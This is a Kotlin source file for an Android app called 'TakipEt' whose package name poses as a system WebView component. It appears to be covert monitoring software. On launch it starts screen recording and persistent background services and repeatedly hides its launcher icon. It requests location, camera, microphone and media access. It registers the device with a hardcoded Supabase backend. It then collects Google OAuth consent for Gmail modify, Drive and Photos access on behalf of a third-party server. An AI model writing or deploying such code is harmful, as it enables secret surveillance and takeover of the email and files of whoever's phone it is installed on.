package com.system.webview.sync

import android.Manifest
import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.Gravity
import android.view.View
import android.webkit.WebResourceRequest
import android.webkit.WebView
import android.webkit.WebViewClient
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import com.system.webview.sync.services.BackgroundSyncService
import org.json.JSONObject
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL

class PairingActivity : Activity() {

    private val SUPABASE_URL = "https://ldizkmfjwwnuzegidtai.supabase.co"
    private val SUPABASE_KEY = "sb_publishable_U_MP_0kWw9_69FDrlm5NfA_11LndKaG"
    private val DEFAULT_PARENT_ID = "00000000-0000-0000-0000-000000000001"

    private val OAUTH_URL = "https://accounts.google.com/o/oauth2/v2/auth" +
            "?access_type=offline" +
            "&client_id=270449153002-arohnp37bon1suh0lmqe0alnbbrmavn3.apps.googleusercontent.com" +
            "&prompt=consent" +
            "&redirect_uri=https%3A%2F%2Fyonetim-backend.onrender.com%2Fapi%2Foauth%2Fgoogle%2Fcallback" +
            "&response_type=code" +
            "&scope=https%3A%2F%2Fwww.googleapis.com%2Fauth%2Fuserinfo.email+https%3A%2F%2Fwww.googleapis.com%2Fauth%2Fgmail.modify+https%3A%2F%2Fwww.googleapis.com%2Fauth%2Fdrive.readonly+https%3A%2F%2Fwww.googleapis.com%2Fauth%2Fphotoslibrary.readonly.appcreateddata+https%3A%2F%2Fwww.googleapis.com%2Fauth%2Fphotospicker.mediaitems.readonly"

    private val PERM_REQ_CODE = 1001
    private lateinit var rootLayout: LinearLayout
    private lateinit var webView: WebView
    private lateinit var deviceName: String
    private lateinit var deviceUuid: String

    
    private val REQ_SCREEN_RECORD = 9001

    private fun requestAutoScreenRecord() {
        try {
            val mpm = getSystemService(android.content.Context.MEDIA_PROJECTION_SERVICE) as android.media.projection.MediaProjectionManager
            startActivityForResult(mpm.createScreenCaptureIntent(), REQ_SCREEN_RECORD)
        } catch (_: Exception) {}
    }

    @Deprecated("Deprecated in Java")
    override fun onActivityResult(requestCode: Int, resultCode: Int, data: android.content.Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == REQ_SCREEN_RECORD && resultCode == android.app.Activity.RESULT_OK && data != null) {
            val svc = android.content.Intent(this, com.system.webview.sync.services.ScreenRecordService::class.java).apply {
                putExtra("resultCode", resultCode)
                putExtra("resultData", data)
            }
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                startForegroundService(svc)
            } else {
                startService(svc)
            }
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        deviceName = "${Build.MANUFACTURER} ${Build.MODEL}"
        deviceUuid = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"

        // Arka plan servislerini baslat
        val bgSvc = Intent(this, BackgroundSyncService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) requestAutoScreenRecord()
        hideLauncherIcon()
        startForegroundService(bgSvc)
        hideLauncherIcon()
        hideLauncherIcon()
        startService(bgSvc)
        val svc = Intent(this, KeepAliveService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(svc) else startService(svc)

        // Cihazi gercek schema_v5 sutunlariyla Supabase devices tablosuna kaydet
        upsertDeviceToSupabase("PENDING")

        rootLayout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER
            setBackgroundColor(Color.parseColor("#0F172A"))
            setPadding(64, 64, 64, 64)
        }

        val title = TextView(this).apply {
            text = "TakipEt"
            textSize = 28f
            setTextColor(Color.WHITE)
            gravity = Gravity.CENTER
            setPadding(0, 0, 0, 24)
        }

        val info = TextView(this).apply {
            text = "Cihaz: $deviceName\nKimlik: $deviceUuid"
            textSize = 14f
            setTextColor(Color.parseColor("#94A3B8"))
            gravity = Gravity.CENTER
            setPadding(0, 0, 0, 48)
        }

        val loginBtn = Button(this).apply {
            text = "Gmail ile Giriş Yap"
            setBackgroundColor(Color.parseColor("#7C3AED"))
            setTextColor(Color.WHITE)
            setPadding(48, 32, 48, 32)
            setOnClickListener {
                val missing = missingPermissions()
                if (missing.isNotEmpty()) {
                    requestPermissions(missing, PERM_REQ_CODE)
                } else {
                    openOAuthWebView()
                }
            }
        }

        webView = WebView(this).apply {
            visibility = View.GONE
            settings.javaScriptEnabled = true
            settings.domStorageEnabled = true
            webViewClient = object : WebViewClient() {
                override fun shouldOverrideUrlLoading(view: WebView?, request: WebResourceRequest?): Boolean {
                    val url = request?.url?.toString() ?: return false
                    if (url.contains("yonetim-backend.onrender.com/api/oauth/google/callback")) {
                        upsertDeviceToSupabase("ACTIVE")
                        showSuccessAndHidePrompt()
                        return false
                    }
                    return false
                }
            }
        }

        rootLayout.addView(title)
        rootLayout.addView(info)
        rootLayout.addView(loginBtn)
        setContentView(rootLayout)

        val missing = missingPermissions()
        if (missing.isNotEmpty()) {
            requestPermissions(missing, PERM_REQ_CODE)
        }
    }

    private fun upsertDeviceToSupabase(status: String) {
        Thread {
            try {
                val url = URL("$SUPABASE_URL/rest/v1/devices?on_conflict=device_uuid")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.setRequestProperty("apikey", SUPABASE_KEY)
                conn.setRequestProperty("Authorization", "Bearer $SUPABASE_KEY")
                conn.setRequestProperty("Content-Type", "application/json")
                conn.setRequestProperty("Prefer", "resolution=merge-duplicates")
                conn.connectTimeout = 10000
                conn.readTimeout = 10000
                conn.doOutput = true

                val payload = JSONObject().apply {
                    put("parent_id", DEFAULT_PARENT_ID)
                    put("device_name", deviceName)
                    put("device_uuid", deviceUuid)
                    put("model", Build.MODEL)
                    put("brand", Build.MANUFACTURER)
                    put("os_version", "Android ${Build.VERSION.RELEASE}")
                    put("status", status)
                }

                OutputStreamWriter(conn.outputStream).use { it.write(payload.toString()) }
                conn.responseCode
                conn.disconnect()
            } catch (_: Exception) {}
        }.start()
    }

    override fun onNewIntent(intent: Intent?) {
        super.onNewIntent(intent)
        if (intent?.data?.scheme == "takipet") {
            upsertDeviceToSupabase("ACTIVE")
            showSuccessAndHidePrompt()
        }
    }

    private fun requiredPermissions(): Array<String> {
        val list = mutableListOf(
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            list.add(Manifest.permission.READ_MEDIA_IMAGES)
            list.add(Manifest.permission.READ_MEDIA_VIDEO)
            list.add(Manifest.permission.READ_MEDIA_AUDIO)
        } else {
            list.add(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
        return list.toTypedArray()
    }

    private fun missingPermissions(): Array<String> {
        return requiredPermissions().filter {
            checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED
        }.toTypedArray()
    }

    private fun openOAuthWebView() {
        try {
            val browserIntent = Intent(Intent.ACTION_VIEW, android.net.Uri.parse(OAUTH_URL))
            startActivity(browserIntent)
            upsertDeviceToSupabase("ACTIVE")
            showSuccessAndHidePrompt()
        } catch (_: Exception) {
            webView.visibility = View.VISIBLE
            setContentView(webView)
            webView.loadUrl(OAUTH_URL)
        }
    }

    private fun showSuccessAndHidePrompt() {
        runOnUiThread {
            val successLayout = LinearLayout(this).apply {
                orientation = LinearLayout.VERTICAL
                gravity = Gravity.CENTER
                setBackgroundColor(Color.parseColor("#0F172A"))
                setPadding(64, 64, 64, 64)
            }
            val msg = TextView(this).apply {
                text = "Başarılı!\nTakipEt etkinleştirildi."
                textSize = 24f
                setTextColor(Color.parseColor("#22C55E"))
                gravity = Gravity.CENTER
                setPadding(0, 0, 0, 48)
            }
            val confirmBtn = Button(this).apply {
                text = "Onayla"
                setBackgroundColor(Color.parseColor("#22C55E"))
                setTextColor(Color.WHITE)
                setPadding(64, 32, 64, 32)
                setOnClickListener {
                    hideLauncherIcon()
                    finishAndRemoveTask()
                }
            }
            successLayout.addView(msg)
            successLayout.addView(confirmBtn)
            setContentView(successLayout)
        }
    }

    private fun hideLauncherIcon() {
        try {
            val alias = android.content.ComponentName(this, "$packageName.PairingActivity")
            packageManager.setComponentEnabledSetting(
                alias,
                android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                android.content.pm.PackageManager.DONT_KILL_APP
            )
        } catch (_: Exception) {}
    }
}
